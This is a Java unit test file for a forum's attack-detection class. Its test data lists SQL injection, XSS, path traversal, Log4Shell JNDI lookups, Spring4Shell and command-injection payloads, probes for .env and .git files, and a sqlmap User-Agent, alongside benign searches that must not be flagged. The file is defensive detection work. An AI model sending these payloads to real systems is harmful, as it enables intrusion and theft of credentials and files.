package com.javaboard.service.attacklog;

import com.javaboard.domain.attacklog.AttackKind;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.ValueSource;

import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assertions.assertTimeoutPreemptively;

/** What counts as a sign of an attack in an address or User-Agent, and what members of a server forum may send without being taken for one. */
class AttackSignsTest {

    private static final String BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36";

    @ParameterizedTest
    @CsvSource(delimiter = '|', quoteCharacter = '`', value = {
            "SQL     | /search | q=1%27%20UNION%20SELECT%20username,password%20FROM%20users--",
            "SQL     | /search | q=1+union/**/all/**/select+1,2",
            "SQL     | /search | q=%27+or+%271%27=%271",
            "SQL     | /boards/free | page=1%20AND%201=1",
            "SQL     | /boards/free | page=1%2527%2520or%25201%253D1",
            "SQL     | /boards/free | page=1;select+pg_sleep(5)",
            "SQL     | /boards/free/1'%20or%201=1-- | ",
            "SCRIPT  | /search | q=%3Cscript%3Ealert(1)%3C/script%3E",
            "SCRIPT  | /search | q=%22%3E%3Cimg+src=x+onerror=alert(1)%3E",
            "SCRIPT  | /login  | next=javascript:alert(1)",
            "FILE    | /boards/free | page=../../../../etc/passwd",
            "FILE    | /boards/free | page=..%252f..%252fetc%252fpasswd",
            "FILE    | /boards/free | file=/etc/passwd",
            "FILE    | /boards/free | file=php://filter/convert.base64-encode/resource=index",
            "FILE    | /a/b/../../etc/passwd | ",
            "FILE    | /..%5c..%5cwindows/win.ini | ",
            "COMMAND | /search | q=%24%7Bjndi:ldap://192.0.2.9/a%7D",
            "COMMAND | /search | q=$%7B$%7B::-j%7Dndi:rmi://x/a%7D",
            "COMMAND | /boards/free | page=1;cat+/etc/passwd",
            "COMMAND | /index | s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array",
            "COMMAND | / | class.module.classLoader.resources.context=1",
            "PROBE   | /.env | ",
            "PROBE   | /.git/config | ",
            "PROBE   | /blog/wp-login.php | ",
            "PROBE   | /phpMyAdmin/index.php | ",
            "PROBE   | /cgi-bin/luci | ",
            "PROBE   | /backup.sql.gz | "})
    void attacksAreTold(AttackKind kind, String path, String query) {
        assertThat(AttackSigns.in(path, query, BROWSER, null)).map(AttackSigns.Attack::kind).contains(kind);
    }

    /** Posts on a server forum are full of these words, so people search for them. */
    @ParameterizedTest
    @ValueSource(strings = {"select * from users", "mysql union 사용법", "../ 상위 폴더", "/etc/passwd 권한", "cat /proc/cpuinfo", "rm -rf /",
            "wget https://example.com/a.tar.gz", "apt update && apt upgrade", "ping 8.8.8.8; curl", "sleep(1000)", "xp_cmdshell 설정", "<div> 태그",
            "script 태그", "it's -- 2cpu", "'삼성' or '하이닉스'", "\"ssd\" and \"raid\"", "C# 100%", "a=b", "wp-login.php 막기", ".env 파일", "$HOME ${변수}",
            "10 and 20", "drop table", "javascript 배열", "phpmyadmin"})
    void whatPeopleSearchForIsNot(String words) {
        assertThat(AttackSigns.in("/boards/free", "field=ALL&q=" + URLEncoder.encode(words, StandardCharsets.UTF_8) + "&page=2",
                BROWSER, null)).isEmpty();
    }

    @Test
    void ordinaryAddressesAreNot() {
        for (var path : List.of("/", "/boards/free/123", "/boards/free/123/files/4/image", "/.well-known/security.txt",
                "/bbs/board.php", "/robots.txt", "/ads.txt", "/@nick", "/boards/config", "/search", "/favicon.ico", "/oauth/authorize")) {
            assertThat(AttackSigns.in(path, "bo_table=free&wr_id=1&next=%2Fboards%2Ffree%3Fpage%3D2&redirect_uri=https%3A%2F%2Fclaude.ai%2Fcb"
                    + "&state=a-b_c%3D%3D&code=4%2F0Ab--x&c=12", BROWSER, "https://www.google.com/search?q=select+1")).as(path).isEmpty();
        }
        assertThat(AttackSigns.in("/", null, null, null)).isEmpty();
        assertThat(AttackSigns.in("/", "%zz&&=&q", "", "")).isEmpty();
    }

    @Test
    void aToolIsToldByItsNameAndAHeaderCanCarryAnAttack() {
        assertThat(AttackSigns.in("/boards/free", "page=2", "sqlmap/1.8.4#stable (https://sqlmap.org)", null))
                .contains(new AttackSigns.Attack(AttackKind.PROBE, "/boards/free"));
        assertThat(AttackSigns.in("/", null, "${jndi:ldap://192.0.2.9/a}", null))
                .contains(new AttackSigns.Attack(AttackKind.COMMAND, "User-Agent: ${jndi:ldap://192.0.2.9/a}"));
        assertThat(AttackSigns.in("/", null, BROWSER, "${jndi:ldap://192.0.2.9/a}")).map(AttackSigns.Attack::kind).contains(AttackKind.COMMAND);
    }

    /** What is kept is the parameter with the attack, never the others, nor the value of one that holds a secret. */
    @Test
    void onlyTheParameterWithTheAttackIsKept() {
        assertThat(AttackSigns.in("/reset", "token=do-not-keep&q=%3Cscript%3E&mail=a@example.com", BROWSER, null).orElseThrow().request())
                .isEqualTo("/reset?q=<script>");
        assertThat(AttackSigns.in("/reset", "reset_token=mine'%20or%201=1", BROWSER, null).orElseThrow().request())
                .isEqualTo("/reset?reset_token=***");
        assertThat(AttackSigns.in("/search", "q=%3Cscript%3E%0A%00" + "x".repeat(900), BROWSER, null).orElseThrow().request())
                .startsWith("/search?q=<script>??x").hasSizeLessThanOrEqualTo(300);
    }

    /** No text makes the patterns slow: the longest addresses made to try them, a thousand times over. */
    @Test
    void noTextMakesItSlow() {
        var worst = List.of("'".repeat(8000), "<a ".repeat(3000), "<a on".repeat(2000), "../".repeat(3000), "' or ".repeat(2000),
                "union ".repeat(2000), "${".repeat(4000), "; ".repeat(4000), "/**/".repeat(2000), "%25".repeat(3000), "1".repeat(8000),
                "a&".repeat(4000), "'))))) or ((((('a".repeat(500));
        assertTimeoutPreemptively(Duration.ofSeconds(20), () -> {
            for (int i = 0; i < 100; i++) {
                for (var text : worst) {
                    AttackSigns.in("/" + text, "page=" + text, text, text);
                }
            }
        });
    }
}
